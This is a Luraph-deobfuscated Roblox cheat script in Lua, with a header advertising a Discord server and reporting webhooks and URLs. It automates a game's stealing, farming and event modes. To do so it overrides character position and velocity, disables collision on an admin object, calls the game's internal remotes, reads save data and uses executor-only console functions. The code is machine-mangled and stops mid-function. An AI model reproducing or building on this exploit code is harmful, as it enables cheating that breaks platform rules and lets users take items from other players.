-- ============================================================================
-- TzuanLogEnv (.lph) Luraph Deobfuscator — Luraph v15.1 (devirt + luaclean)
-- Discord https://discord.com/invite/usv255Pw4t
-- Time: 115761.64 ms | Strings: 3000 | URLs: 7 | Webhooks: 2
-- ============================================================================

local function __geniter_packed(f, s, var)
	local c = coroutine.wrap(function(a, b, v)
		coroutine.yield()

		for k, v2, v3, v4, v5, v6, v7, v8, v9, v10 in a, b, v do
			coroutine.yield(true, { k, v2, v3, v4, v5, v6, v7, v8, v9, v10 })
		end
	end)

	c(f, s, var)
	return c
end

local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local RunService = game:GetService("RunService")
local UserInputService = game:GetService("UserInputService")
local HttpService = game:GetService("HttpService")
local TeleportService = game:GetService("TeleportService")
local Workspace = game:GetService("Workspace")
local Lighting = game:GetService("Lighting")
local Stats = game:GetService("Stats")
local CollectionService = game:GetService("CollectionService")
local TweenService = game:GetService("TweenService")

if not game:IsLoaded() then
	game.Loaded:Wait()
end

local tbl = {}

local tbl2 = {
	Running = true,
	Timers = {},
	Status = "Đang rảnh",
	Stats = { Delivered = 0, Lost = 0, Placed = 0, Hatched = 0, Sold = 0, Earned = 0 },
	Started = os.clock(),
	Jobs = {},
	Chores = {},
	SwapNeeds = {},
}

local tbl3 = {}
local tbl4 = {}
local tbl5 = {}
local tbl6 = {}
local tbl7 = {}
local tbl8 = {}
local tbl9 = {}
local tbl10 = {}
local tbl11 = {}
local tbl12 = {}
local tbl13 = {}
local tbl14 = {}
local tbl15 = {}
local tbl16 = {}
local tbl17 = {}
local tbl18 = {}
local tbl19 = {}
local tbl20 = {}
local tbl21 = {}
local tbl22 = {}
local tbl23 = {}
local tbl24 = {}
local tbl25 = { After = {} }
tbl2.Every = function(D, S)
	if os.clock() - (tbl2.Timers[D] or -1 / 0) < S then
		return false
	end
	tbl2.Timers[D] = os.clock()
	return true
end
tbl2.Diagnostics = {}
tbl2.DiagnosticSeen = {}
tbl2.Phase = "LoadFunctions"
tbl2.PhaseAt = os.clock()
tbl2.Heartbeat = os.clock()

tbl2.Trace = function(arg)
	local str = tostring(arg)
	local tbl26

	if type(debug) == "table" then
		tbl26 = debug
	else
		tbl26 = {}
	end

	if type(tbl26.traceback) == "function" then
		local ok, result = pcall(tbl26.traceback, str, 3)

		if ok then
			local v = result
			if type(v) == "string" then
				return v
			end
		end
	end

	return str
end

tbl2.Progress = function(phase)
	tbl2.Phase = phase
	tbl2.PhaseAt = os.clock()
	tbl2.Heartbeat = os.clock()
end

tbl2.Fault = function(arg, arg2)
	local v = tbl2.Trace(arg2)
	local str = tostring(arg) .. "\n" .. v
	if os.clock() - (tbl2.DiagnosticSeen[str] or -math.huge) < 60 then
		return v
	end
	tbl2.DiagnosticSeen[str] = os.clock()
	tbl2.Log("ERROR", tostring(arg) .. ": " .. tostring(arg2))

	if #tbl2.Diagnostics < 12 then
		local insert = table.insert
		local diagnostics = tbl2.Diagnostics
		local tbl26 = { Scope = tostring(arg), Trace = string.sub(v, 1, 1800) }
		local v2 = tostring
		local phase = tbl2.Phase
		local v3, str2

		if phase then
			v3 = v2
			str2 = phase
		else
			v3 = v2
			str2 = "?"
		end

		tbl26.Phase = v3(str2)
		local v4 = tostring
		local job = tbl2.Job
		local v5, lastJob

		if job then
			v5 = v4
			lastJob = job
		else
			v5 = v4
			lastJob = tbl2.LastJob or "-"
		end

		tbl26.Job = v5(lastJob)
		tbl26.At = os.time()
		insert(diagnostics, tbl26)
	end

	return v
end

tbl2.Guard = function(arg, arg2)
	return xpcall(arg2, function(arg3)
		return tbl2.Fault(arg, arg3)
	end)
end

tbl2.Loop = function(D, S, M)
	task.spawn(function()
		local a = M or "Loop"
		while tbl2.Running do
			tbl2.Heartbeat = os.clock()
			tbl2.Guard(a, S)
			task.wait(D)
		end
	end)
end
tbl2.Connections = {}

tbl2.Connect = function(arg, arg2)
	local connection = arg:Connect(arg2)
	table.insert(tbl2.Connections, connection)
	return connection
end

tbl2.Colors = { INFO = "\27[36m", OK = "\27[32m", WARN = "\27[33m", ERROR = "\27[31m", NGON = "\27[35m" }
tbl2.Lines = {}

tbl2.Log = function(arg, arg2)
	local str = os.date("%H:%M:%S") .. " [" .. tostring(arg) .. "] " .. tostring(arg2)
	table.insert(tbl2.Lines, str)

	if #tbl2.Lines > 60 then
		table.remove(tbl2.Lines, 1)
	end

	if tbl.Console then
		if not rconsoleprint then
			return
		end

		pcall(rconsoleprint, (tbl2.Colors[arg] or "") .. str .. "\27[0m")
		return
	end
end

tbl2.Groups = {
	Steal = { "ModeSteal" },
	Farm = { "ModeFarm" },
	Events = { "ModeEvents", "AutoEvents" },
	Halloween = { "ModeHalloween", "AutoHalloweenStack" },
}

tbl2.JobGroups = { Steal = "Steal", Treadmill = "Steal", Home = "Farm" }
tbl2.Shown = {}

tbl2.Island = function(arg, arg2, arg3)
	local tbl26 = { arg }
	local v, v2, v3 = ipairs(tbl2.Groups[arg3 or ""] or {})
	local v4 = __geniter_packed(v, v2, v3)

	while true do
		local v5 = table.pack(v4())

		if v5[1] then
			table.insert(tbl26, (v5[2])[2])
		else
			break
		end
	end

	local v5, v6, v7 = ipairs(tbl26)
	local v8 = __geniter_packed(v5, v6, v7)

	while true do
		local v11 = table.pack(v8())

		if not v11[1] then
			break
		end

		local v12 = (v11[2])[2]
		local elements = tbl25.Elements
		local v13, v14, v15, v16, v17, v18

		if elements then
			local v19 = v8

			v13 = tbl25.Elements[v12]
			v14 = v19
		else
			local v19 = v8

			v13 = elements
			v14 = v19
		end

		if v13 then
			if tbl[v12] == true then
				if tbl2.Shown[v12] == arg2 then
					v8 = v14
				else
					tbl2.Shown[v12] = arg2
					pcall(v13.Status, arg2)
					v8 = v14
				end
			else
				v8 = v14
			end
		else
			v8 = v14
		end
	end
end

tbl2.Say = function(status)
	if tbl2.Status == status then
		return
	end
	tbl2.Status = status
	tbl2.Log("INFO", status)
	local job = tbl2.Job

	if job then
		local str = status:gsub("^Halloween: ", "")
		local v = pairs
		local jobKeys = tbl2.JobKeys or {}
		local v2 = job
		local v3 = str
		local v4 = v2

		for k, jobKey in v(jobKeys) do
			if jobKey == v4 then
				tbl2.Island(k, v3, tbl2.JobGroups[v4])
			end
		end

		return
	end
end

tbl2.IdleNotes = {}

tbl2.IdleReason = function()
	local tbl26 = {}
	local v, v2, v3 = ipairs(tbl2.IdleNotes)
	local v4 = __geniter_packed(v, v2, v3)

	while true do
		local v7 = table.pack(v4())

		if not v7[1] then
			break
		end

		local ok, result = pcall((v7[2])[2])

		if ok then
			local v8 = v4

			local v13 = result
			local v14 = v8

			if type(v13) == "string" then
				if #v13 > 0 then
					if #tbl26 < 2 then
						table.insert(tbl26, v13)
						v4 = v14
					else
						v4 = v14
					end
				else
					v4 = v14
				end
			else
				v4 = v14
			end
		end
	end

	if #tbl26 == 0 then
		return "Đang rảnh"
	end
	return table.concat(tbl26, " · ")
end

tbl2.Count = function(arg, arg2)
	tbl2.Stats[arg] = (tbl2.Stats[arg] or 0) + (arg2 or 1)
end

tbl3.Root = function()
	if tbl3.Folder then
		return tbl3.Folder
	end
	local packages = ReplicatedStorage:FindFirstChild("Packages")
	local v = tbl3
	local v2, networking

	if packages then
		local v3 = packages
		v2 = v
		networking = v3:FindFirstChild("Networking")
	else
		local v3 = packages
		v2 = v
		networking = v3
	end

	v2.Folder = networking
	return tbl3.Folder
end

tbl3.Get = function(arg)
	local v = tbl3.Root()
	return v and v:FindFirstChild(arg)
end

tbl3.Invoke = function(arg, arg2, ...)
	local v = tbl3.Get(arg)
	if not v then
		return false, "missing " .. arg
	end
	local v2 = table.pack(...)
	local v3 = nil

	task.spawn(function()
		v3 = table.pack(pcall(function()
			return v:InvokeServer(table.unpack(v2, 1, v2.n))
		end))
	end)

	local now = os.clock()

	if v3 then
		return table.unpack(v3, 1, v3.n)
	end

	while os.clock() - now < arg2 do
		task.wait(0.05)
	end

	return false, "timeout"
end

tbl3.Fire = function(arg, ...)
	local v = tbl3.Get(arg)
	if not v then
		return false
	end
	local v2 = table.pack(...)

	return pcall(function()
		v:FireServer(table.unpack(v2, 1, v2.n))
	end)
end

tbl3.On = function(arg, arg2)
	task.spawn(function()
		local packages = tbl3.Root() or ReplicatedStorage:WaitForChild("Packages", 60) and tbl3.Root()

		if packages then
			packages = packages:FindFirstChild(arg) or packages:WaitForChild(arg, 120)
		end

		if packages then
			tbl2.Connect(packages.OnClientEvent, arg2)
			return
		end
	end)
end

tbl4.Modules = {}

tbl4.Require = function(arg)
	if tbl4.Modules[arg] ~= nil then
		return tbl4.Modules[arg] or nil
	end

	local v = ReplicatedStorage

	for match in arg:gmatch("[^%.]+") do
		v = v and v:FindFirstChild(match)
	end

	local ok, result = pcall(function()
		return v and require(v)
	end)

	local modules = tbl4.Modules

	if ok then
		local v2 = result

		if v2 then
			modules[arg] = v2
		else
			modules[arg] = false
		end
	else
		modules[arg] = false
	end

	local v2

	if ok then
		v2 = result or nil
	else
		v2 = nil
		return v2
	end

	return v2
end

tbl4.Flag = function(arg, arg2, arg3)
	local v = tbl4.Require("Shared.Flags." .. arg)
	v = v and v[arg2]

	if type(v) ~= "table" then
		return arg3
	end

	if type(v.Get) ~= "function" then
		return arg3
	end

	local ok, result = pcall(v.Get, v)

	if not ok then
		return arg3
	end

	local v2 = result
	if v2 == nil then
		return arg3
	end
	return v2
end

tbl4.Build = function()
	local Rarity = tbl4.Require("Data.Rarity")
	local Assets = tbl4.Require("Data.Assets")
	local tbl26 = {}
	local v = pairs
	local v2 = Rarity
	local v3, v4, v5, rarities

	if v2 then
		v3 = Assets
		v4 = tbl26
		v5 = v
		rarities = v2.Rarities or {}
	else
		v3 = Assets
		v4 = tbl26
		v5 = v
		rarities = {}
	end

	local v6, v7, v8 = v5(rarities)
	local v9 = __geniter_packed(v6, v7, v8)

	while true do
		local v12 = table.pack(v9())

		if not v12[1] then
			break
		end

		local insert = table.insert
		local tbl27 = { Name = (v12[2])[1] }
		local num = tonumber((v12[2])[2].Rank)
		local v13, v14, rank, v15, v16, v17, v18, v19

		if num then
			local v20 = v9

			v13 = insert
			v14 = tbl27
			rank = num
			v15 = v20
		else
			local v20 = v9

			v13 = insert
			v14 = tbl27
			rank = 0
			v15 = v20
		end

		v14.Rank = rank
		v13(v4, v14)
		v9 = v15
	end

	table.sort(v4, function(arg, arg2)
		if arg.Rank == arg2.Rank then
			return arg.Name < arg2.Name
		end
		return arg.Rank < arg2.Rank
	end)

	tbl4.Ranks = {}
	tbl4.RarityNames = {}
	local v12, v13, v14 = ipairs(v4)
	local v15 = __geniter_packed(v12, v13, v14)

	while true do
		local v16 = table.pack(v15())

		if not v16[1] then
			break
		end

		local v17 = (v16[2])[2]
		tbl4.Ranks[v17.Name] = (v16[2])[1]
		table.insert(tbl4.RarityNames, v17.Name)
	end

	tbl4.SpeciesNames = {}
	tbl4.Species = {}
	local v16 = pairs
	local v17, directory

	if v3 then
		local v18 = v3
		v17 = v16
		directory = v18.Directory or {}
	else
		v17 = v16
		directory = {}
	end

	local v18, v19, v20 = v17(directory)
	local v21 = __geniter_packed(v18, v19, v20)

	while true do
		local v24 = table.pack(v21())

		if not v24[1] then
			break
		end

		local v25 = (v24[2])[1]
		local v26 = (v24[2])[2]
		local flag = type(v26.Rarity) == "table"
		local id, v27, v28, v29, v30, v31

		if flag then
			local v32 = v21

			id = v26.Rarity._id
			v27 = v32
		else
			local v32 = v21

			id = flag
			v27 = v32
		end

		id = id or v26.Rarity
		local species = tbl4.Species
		local tbl27 = {}
		local v32 = tostring
		local v33 = id
		local v34, v35, v36, str, v37, v38, v39, v40, v41

		if v33 then
			local v42 = v27

			v34 = species
			v35 = tbl27
			v36 = v32
			str = v33
			v37 = v42
		else
			local v42 = v27

			v34 = species
			v35 = tbl27
			v36 = v32
			str = ""
			v37 = v42
		end

		v35.Rarity = v36(str)
		v35.CannotFuse = v26.CannotFuse == true
		v34[v25] = v35
		table.insert(tbl4.SpeciesNames, v25)
		v21 = v37
	end

	table.sort(tbl4.SpeciesNames)
	tbl4.Areas = table.clone(tbl4.Zones)
	task.spawn(tbl4.LearnAreas)
end

tbl4.Zones = {
	"Forest",
	"Lake",
	"Desert",
	"Jungle",
	"Snow",
	"Volcano",
	"Abyss Ocean",
	"Prehistoric",
	"Cosmic",
	"Cherry Blossom",
	"Titan Temple",
	"Light Dark",
	"Enchanted Forest",
}

tbl4.AddArea = function(arg)
	if type(arg) == "string" then
		if arg == "" then
			return
		end

		if table.find(tbl4.Areas, arg) then
			return
		end
		table.insert(tbl4.Areas, arg)
		return
	end
end

tbl4.LearnAreas = function()
	local EggState = tbl4.Require("Client.EggState")

	local ok, result = pcall(function()
		return EggState and EggState.ReadFieldEggs()
	end)

	local records

	if ok then
		local v = result

		if type(v) == "table" then
			if type(v.Records) == "table" then
				records = v.Records or {}
			else
				records = {}
			end
		else
			records = {}
		end
	else
		records = {}
	end

	local v, v2, v3 = pairs(records)

	for _, v6 in v, v2, v3 do
		local addArea = tbl4.AddArea
		local flag = type(v6) == "table"
		local v7, areaId, v8, v9, v10, v11

		if flag then
			v7 = addArea

			areaId = v6.AreaId
		else
			v7 = addArea
			areaId = flag
		end

		if not areaId then
			areaId = nil
		end

		v7(areaId)
	end
end

tbl4.RarityOf = function(arg)
	local species = tbl4.Species and tbl4.Species[arg]
	local rarity

	if species then
		rarity = species.Rarity or ""
	else
		rarity = ""
		return rarity
	end

	return rarity
end

tbl4.Rank = function(arg)
	local n

	if tbl4.Ranks then
		n = tbl4.Ranks[arg] or 0
	else
		n = 0
		return n
	end

	return n
end

tbl4.Rate = function(arg, arg2, mutations)
	local AssetEarnings = tbl4.Require("Shared.Util.AssetEarnings")

	if not AssetEarnings then
		return 0
	end

	local v = pcall
	local ratePerSecond = AssetEarnings.RatePerSecond
	local tbl26 = { Category = arg }
	local v2 = arg2
	local v3, v4, v5, scale

	if v2 then
		v3 = v
		v4 = ratePerSecond
		v5 = tbl26
		scale = v2
	else
		v3 = v
		v4 = ratePerSecond
		v5 = tbl26
		scale = 1
	end

	v5.Scale = scale
	v5.Mutations = mutations or {}
	local v6, v7 = v3(v4, v5)
	local n

	if v6 then
		n = tonumber(v7) or 0
	else
		n = 0
		return n
	end

	return n
end

tbl4.Suffixes = { "", "K", "M", "B", "T", "Qa", "Qi", "Sx" }

tbl4.Format = function(arg)
	local n = tonumber(arg) or 0
	local n2 = 1

	while math.abs(n) >= 1000 do
		if n2 < #tbl4.Suffixes then
			n /= 1000
			n2 += 1
			continue
		end

		break
	end

	if n2 == 1 then
		return tostring(math.floor(n))
	end
	local str = string.format("%.2f", n)
	local v = tbl4.Suffixes[n2]
	return str:gsub("%.?0+$", "") .. v
end

tbl4.Parse = function(arg)
	local match, v = tostring(arg or ""):gsub("[%s,%$]", ""):upper():match("^([%d%.]+)(%a*)$")

	if not match then
		return 0
	end

	for i, suffixe in ipairs(tbl4.Suffixes) do
		if suffixe:upper() == v then
			return (tonumber(match) or 0) * 1000 ^ (i - 1)
		end
	end

	return tonumber(match) or 0
end

tbl5.Get = function()
	if tbl5.Cache then
		local at = tbl5.At
		if os.clock() - at < 0.5 then
			return tbl5.Cache
		end
	end

	local Save = tbl4.Require("Shared.Save")

	local ok, result = pcall(function()
		return Save and Save.Peek()
	end)

	local v = tbl5
	local v2, cache

	if ok then
		local v3 = result
		local v4 = v

		if type(v3) == "table" then
			if v3 then
				local v5 = v3
				v2 = v4
				cache = v5
			else
				v2 = v4
				cache = tbl5.Cache or {}
			end
		else
			v2 = v4
			cache = tbl5.Cache or {}
		end
	else
		v2 = v
		cache = tbl5.Cache or {}
	end

	v2.Cache = cache
	tbl5.At = os.clock()
	return tbl5.Cache
end

tbl5.Money = function()
	return tonumber(tbl5.Get().Money) or 0
end

tbl5.Stat = function(arg)
	local leaderstats = Players.LocalPlayer:FindFirstChild("leaderstats")
	leaderstats = leaderstats and leaderstats:FindFirstChild(arg)
	local n

	if leaderstats then
		n = tonumber(leaderstats.Value) or 0
	else
		n = 0
		return n
	end

	return n
end

tbl6.Character = function()
	return Players.LocalPlayer.Character
end

tbl6.Root = function()
	local character = Players.LocalPlayer.Character
	return character and character:FindFirstChild("HumanoidRootPart")
end

tbl6.Humanoid = function()
	local character = Players.LocalPlayer.Character
	return character and character:FindFirstChildOfClass("Humanoid")
end

tbl6.Alive = function()
	local v = tbl6.Humanoid()
	return v ~= nil and v.Health > 0 and tbl6.Root() ~= nil
end

tbl6.Ping = function()
	local ok, result = pcall(function()
		return Stats.Network.ServerStatsItem["Data Ping"]:GetValue() / 1000
	end)

	local n

	if ok then
		n = math.clamp(result, 0, 2) or 0.1
	else
		n = 0.1
		return n
	end

	return n
end

tbl6.Ground = function(V)
	local a = RaycastParams.new()
	a.FilterType = Enum.RaycastFilterType.Exclude
	local j, Y = {}, Players.LocalPlayer
	do
		(function(V, S, ...)
			local M = table.pack(...)
			table.move(M, 1, M.n, S + 1, V)
		end)(j, 0, Y.Character)
	end
	a.FilterDescendantsInstances = j
	j = Workspace:Raycast(V + Vector3.new(0, 6, 0), Vector3.new(0, -46, 0), a)
	return j and j.Position.Y + 3.1 or nil
end

tbl6.WalkSpeed = function()
	local v = tbl6.Humanoid()
	local walkSpeed

	if v then
		walkSpeed = v.WalkSpeed or 16
	else
		walkSpeed = 16
		return walkSpeed
	end

	return walkSpeed
end

tbl6.Plot = function()
	if tbl6.Home and tbl6.Home.Parent then
		return tbl6.Home
	end

	local plots = Workspace:FindFirstChild("Plots")
	local localPlayer = Players.LocalPlayer
	local v = ipairs
	local v2, children

	if plots then
		local v3 = plots
		v2 = v
		children = v3:GetChildren() or {}
	else
		v2 = v
		children = {}
	end

	local v3, v4, v5 = v2(children)

	for _, v8 in v3, v4, v5 do
		local plotSign = v8:FindFirstChild("PlotSign", true)
		local playerIcon, playerName, v9, v10, v11, v12

		if plotSign then
			playerIcon = plotSign:FindFirstChild("PlayerIcon", true)
			playerName = plotSign
		else
			playerIcon = plotSign
			playerName = plotSign
		end

		playerName = playerName and playerName:FindFirstChild("PlayerName", true)
		local isImageLabel, v13, v14, v15, v16

		if playerIcon then
			isImageLabel = playerIcon:IsA("ImageLabel")
		else
			isImageLabel = playerIcon
		end

		local v17, v18, v19, v20, v21, pos

		if isImageLabel then
			local image = playerIcon.Image
			v21 = playerName
			pos = image:find(tostring(localPlayer.UserId), 1, true)
		else
			v21 = playerName
			pos = isImageLabel
		end

		if pos then
			tbl6.Home = v8
			return v8
		end

		if v21 then
			if v21:IsA("TextLabel") then
				if v21.Text == localPlayer.Name then
					tbl6.Home = v8
					return v8
				end

				if v21.Text == localPlayer.DisplayName then
					tbl6.Home = v8
					return v8
				end

				continue
			end

			continue
		end
	end

	return nil
end

tbl7.Token = 0
tbl7.Relocates = 0
tbl7.LastRelocate = 0
tbl7.Face = CFrame.Angles(0, 1.5707963267948966, 0)
tbl7.LaneMin = -425
tbl7.LaneMax = -305
tbl7.LaneClearance = 8

tbl7.Cancel = function()
	local flag = tbl7.Moving == true
	tbl7.Token = tbl7.Token + 1
	tbl7.Moving = false
	local v = tbl6.Root()

	if v then
		local v2 = v
		v2.AssemblyLinearVelocity = Vector3.zero
		local v3 = tbl6.Humanoid()

		if not flag then
			return
		end

		local v4 = v2
		local v5 = v3
		if not v5 then
			return
		end

		v5:MoveTo(v4.Position)
		return
	end
end

tbl7.Line = function()
	local world = Workspace:FindFirstChild("World")
	world = world and world:FindFirstChild("Areas")
	world = world and world:FindFirstChild("SeparationLine")

	if world and world:IsA("BasePart") then
		return world.Position.X, world.Position.Y + 3.2
	end

	return 552.2, 70.85
end

tbl7.Obstacles = function()
	if not tbl2.Every("LaneObstacles", 2) and tbl7.Blocked then
		return tbl7.Blocked
	end

	local v = tbl7.Line()
	local tbl26 = {}
	local v2 = tbl7.Portal()
	local v3, v4

	if v2 then
		local v5 = v
		v3 = tbl26
		v4 = v5

		if math.abs(v2.Position.X - v4) < 60 then
			table.insert(v3, { v2.Position.Z - 28, v2.Position.Z + 28 })
		end
	else
		local v5 = v
		v3 = tbl26
		v4 = v5
	end

	local adminTreadmill = Workspace:FindFirstChild("AdminTreadmill")
	local v5, v6, ok, result, result2

	if adminTreadmill then
		local v7 = v3
		v5 = v4
		v6 = v7
		ok, result, result2 = pcall(adminTreadmill.GetBoundingBox, adminTreadmill)
	else
		local v7 = v3
		v5 = v4
		v6 = v7
		result = nil
		result2 = nil
		ok = false
	end

	local v7

	if ok then
		if result then
			local n = 60 + result2.X / 2

			if math.abs(result.Position.X - v5) < n then
				local v8 = adminTreadmill
				local v9 = result2
				table.insert(v6, { result.Position.Z - v9.Z / 2 - 6, result.Position.Z + v9.Z / 2 + 6 })
				local v10, v11, v12 = ipairs(v8:GetDescendants())
				v7 = v6

				for _, v13 in v10, v11, v12 do
					if v13:IsA("BasePart") and v13.CanCollide then
						v13.CanCollide = false
					end
				end
			else
				v7 = v6
			end
		else
			v7 = v6
		end
	else
		v7 = v6
	end

	tbl7.Blocked = v7
	return v7
end

tbl7.Free = function(arg, arg2, arg3)
	local n = arg3 or 0

	for _, v in ipairs(arg2) do
		if arg >= v[1] - n and arg <= v[2] + n then
			return false
		end
	end

	return true
end

tbl7.Lane = function(arg)
	local laneMin = tbl7.LaneMin
	local laneMax = tbl7.LaneMax
	local laneClearance = tbl7.LaneClearance
	local n = math.clamp(arg, laneMin, laneMax)
	local v = tbl7.Obstacles()
	if tbl7.Free(n, v, laneClearance) then
		return n
	end
	local v2 = laneMax
	local tbl26 = { laneMin, v2 }
	local v3 = v2
	local v4 = n

	for _, v5 in ipairs(v) do
		table.insert(tbl26, v5[1] - laneClearance - 1)
		table.insert(tbl26, v5[2] + laneClearance + 1)
	end

	local v5, v6, v7 = ipairs(tbl26)
	local huge = math.huge
	local v8 = laneMin

	for _, v9 in v5, v6, v7 do
		if v9 >= laneMin and v9 <= v3 and tbl7.Free(v9, v, laneClearance) and math.abs(v9 - v4) < huge then
			local v10 = v4
			v4 = v10
			huge = math.abs(v9 - v10)
			v8 = v9
		end
	end

	return v8
end

tbl7.Home = function(arg)
	local v, v2 = tbl7.Line()
	local vector = Vector3.new
	local n = v - 24
	local lane = tbl7.Lane
	local v3 = arg
	local v4, v5, v6, v7, n2

	if v3 then
		v4 = v2
		v5 = vector
		v6 = n
		v7 = lane
		n2 = v3
	else
		v4 = v2
		v5 = vector
		v6 = n
		v7 = lane
		n2 = -364
	end

	return v5(v6, v4, v7(n2))
end

tbl7.Field = function(arg)
	return arg.X > tbl7.Line()
end

tbl7.Paused = function()
	return tbl7.Hold ~= nil and tbl7.Hold() == true
end

tbl7.HoldAt = function(D, a)
	local j, Y, N = tbl7.Token, os.clock() + a, tbl6.Character()
	repeat
		a = tbl6.Root()
		if a then
			if j ~= tbl7.Token then
				return false
			elseif tbl6.Character() ~= N then
				return false
			end
		else
			return false
		end
		a.CFrame = D
		a.AssemblyLinearVelocity = Vector3.new(0.0, 0.0, 0.0)
		RunService.Heartbeat:Wait()
	until os.clock() >= Y
	return true
end

tbl7.Walk = function(arg, arg2)
	local token = tbl7.Token
	local v = tbl6.Humanoid()
	local now = os.clock()

	if not v then
		return "dead"
	end

	while token == tbl7.Token do
		local v2 = tbl6.Root()

		if not v2 then
			return "dead"
		end

		if not tbl6.Alive() then
			return "dead"
		end

		if ((arg - v2.Position) * Vector3.new(1, 0, 1)).Magnitude < 3 then
			return "arrived"
		end

		if os.clock() - now > (arg2 or 30) then
			return "timeout"
		end
		v:MoveTo(arg)
		task.wait(0.15)
		continue
	end

	return "cancel"
end

tbl7.Waypoints = function(arg, arg2)
	local v = tbl7.Line()
	if (arg.X - v) * (arg2.X - v) >= 0 then
		return { arg2 }
	end
	local lane = tbl7.Lane
	local z

	if arg2.X > v then
		z = arg2.Z or arg.Z
	else
		z = arg.Z
	end

	local v2 = lane(z)
	local n

	if arg2.X > v then
		n = 1
	else
		n = -1
	end

	local tbl26 = {}
	local vector = Vector3.new(v - n * 12, arg2.Y, v2)
	local vector2 = Vector3.new(v + n * 12, arg2.Y, v2)
	tbl26[1] = vector
	tbl26[2] = vector2
	tbl26[3] = arg2
	return tbl26
end

tbl7.Drive = function(D, a, j, Y)
	local N = D.Position
	local o = (a - N) * Vector3.new(1, 0, 1)
	local E = o.Magnitude
	if tbl7.Paused() then
		D.AssemblyLinearVelocity = Vector3.new(0.0, 0.0, 0.0)
		return
	elseif E < 0.05 then
		D.AssemblyLinearVelocity = Vector3.new(0.0, 0.0, 0.0)
		return
	end
	if not (tbl7.Field(N)) and not Y.Lobby then
		local Y = tbl6.Humanoid()
		if not Y then
			return
		end
		Y:MoveTo(Vector3.new(a.X, N.Y, a.Z))
		return
	end
	if not (tbl7.Swapped()) then
		if tbl2.Vetoed then
			if not (tbl2.Vetoed()) then
				tbl7.Swap()
			end
		else
			tbl7.Swap()
		end
	end
	local V, M = tbl6.Ground(N) or a.Y, o.Unit * math.min(j, E / 0.05)
	a = math.clamp((V - N.Y) / 0.12, -j * 0.5, j * 0.5)
	D.CFrame = CFrame.lookAt(N, N + o.Unit)
	D.AssemblyLinearVelocity = Vector3.new(M.X, a, M.Z)
end
tbl7.Steer = function(D, j, Y)
	local N, o, E, i, A, c, t, L =
		tbl7.Token, Y.Slack or 3, Y.Budget or 120, os.clock(), tbl6.Character(), nil, os.clock(), 0
	while true do
		local h = tbl7.Token
		if not (N == h) then
			break
		end
		h = tbl6.Root()
		if h then
			if not tbl6.Alive() then
				return "dead"
			end

			if tbl6.Character() ~= A then
				return "dead"
			end
		else
			return "dead"
		end
		if h.Anchored and not (tbl7.Paused()) then
			tbl3.Invoke("RF/Treadmill/AskDoff", 3)
			task.wait(0.4)
		end
		local A, r, b = h.Position, RunService.Heartbeat:Wait(), h.Position
		if ((D - b) * Vector3.new(1, 0, 1)).Magnitude <= o then
			return "arrived"
		end
		if os.clock() - i > E then
			return "timeout"
		end
		if Y.Abort and Y.Abort() then
			return "abort"
		end
		if N ~= tbl7.Token then
			return "cancel"
		end
		if (b - A).Magnitude > j * r * 2 + 15 then
			tbl7.Pulled = (tbl7.Pulled or 0) + 1
			h.AssemblyLinearVelocity = Vector3.new(0.0, 0.0, 0.0)
			task.wait(0.6)
			c, t = nil, os.clock()
		else
			tbl7.Drive(h, D, j, Y)
		end
		t = if tbl7.Paused() then os.clock() else t
		if if c then (b - c).Magnitude > 2 else not c then
			c, t = b, os.clock()
		else
			if os.clock() - t > 3 then
				L += 1
				if L > 3 then
					return "stuck"
				end
				if h.Anchored then
					tbl3.Invoke("RF/Treadmill/AskDoff", 3)
				else
					r = tbl6.Humanoid()
					h.AssemblyLinearVelocity = Vector3.new(0.0, 0.0, 0.0)
					if r then
						r:MoveTo(b + Vector3.new(0, 0, b.Z > -364 and -8 or 8))
					end
					task.wait(0.4)
				end
				t = os.clock()
			end
		end
	end
	return "cancel"
end

tbl7.Run = function(arg, arg2, arg3)
	tbl7.Moving = true
	local ok, result = pcall(tbl7.Steer, arg, arg2, arg3 or {})
	local v = tbl6.Root()
	tbl7.Moving = false
	local v2

	if v then
		local v3 = ok
		local v4 = result
		local v5 = v

		if v5.Anchored then
			if v3 then
				v2 = v4
				return v2
			end
			v2 = v4
		else
			v5.AssemblyLinearVelocity = Vector3.zero
			if v3 then
				v2 = v4
				return v2
			end
			v2 = v4
		end
	else
		v2 = result
		if ok then
			return v2
		end
	end

	tbl2.Log("ERROR", "Run: " .. tostring(v2))
	return "error"
end

tbl7.GoTo = function(arg, arg2, arg3)
	local v = tbl6.Root()

	if not v then
		return "dead"
	end

	local n = arg2 or tbl6.WalkSpeed() * 1.2
	local v2, v3, v4 = ipairs(tbl7.Waypoints(v.Position, arg))
	local v5 = n

	for _, v6 in v2, v3, v4 do
		local v7 = tbl7.Run(v6, v5, arg3)
		if v7 == "arrived" then
			continue
		end
		return v7
	end

	return "arrived"
end

tbl7.Hop = function(D, a, j)
	local Y, N = tbl7.Token, tbl6.Root()
	if N and N.Anchored and not (tbl7.Paused()) then
		tbl3.Invoke("RF/Treadmill/AskDoff", 3)
		task.wait(0.4)
	end
	N = ipairs
	for M, o in N(D) do
		while true do
			local D = tbl7.Paused() and Y == tbl7.Token
			if not D then
				break
			end
			task.wait(0.1)
		end
		if Y ~= tbl7.Token then
			return "cancel"
		end
		if not (tbl7.HoldAt(CFrame.new(o) * tbl7.Face, a)) then
			return "cancel"
		end
		local D = tbl6.Root()
		if D and (D.Position - o).Magnitude > 20 then
			tbl7.Pulled = (tbl7.Pulled or 0) + 1
			tbl7.HoldAt(CFrame.new(o) * tbl7.Face, 0.5)
		end
		if j and j(M, o) == false then
			return "abort"
		end
	end
	return "arrived"
end

tbl7.Path = function(arg, arg2, arg3)
	local tbl26 = {}
	local n = math.max(math.ceil((arg2 - arg).Magnitude / arg3), 1)
	for idx = 1, n + 0 do
		table.insert(tbl26, arg:Lerp(arg2, idx / n))
	end

	return tbl26
end

tbl7.Floor = function(arg)
	local raycastParams = RaycastParams.new()
	raycastParams.FilterType = Enum.RaycastFilterType.Exclude
	raycastParams.FilterDescendantsInstances = { Players.LocalPlayer.Character }
	local hit = Workspace:Raycast(arg + Vector3.new(0, 80, 0), Vector3.new(0, -260, 0), raycastParams)
	local n

	if hit then
		n = hit.Position.Y + 3.1
	else
		n = arg.Y
	end

	return n
end

tbl7.GroundPath = function(arg, arg2, arg3)
	local tbl26 = {}

	for _, v in ipairs(tbl7.Path(arg, arg2, arg3)) do
		local z = v.Z
		table.insert(tbl26, Vector3.new(v.X, tbl7.Floor(v), z))
	end

	return tbl26
end

tbl7.Rebind = function(cameraSubject)
	local localPlayer = Players.LocalPlayer
	local currentCamera = Workspace.CurrentCamera

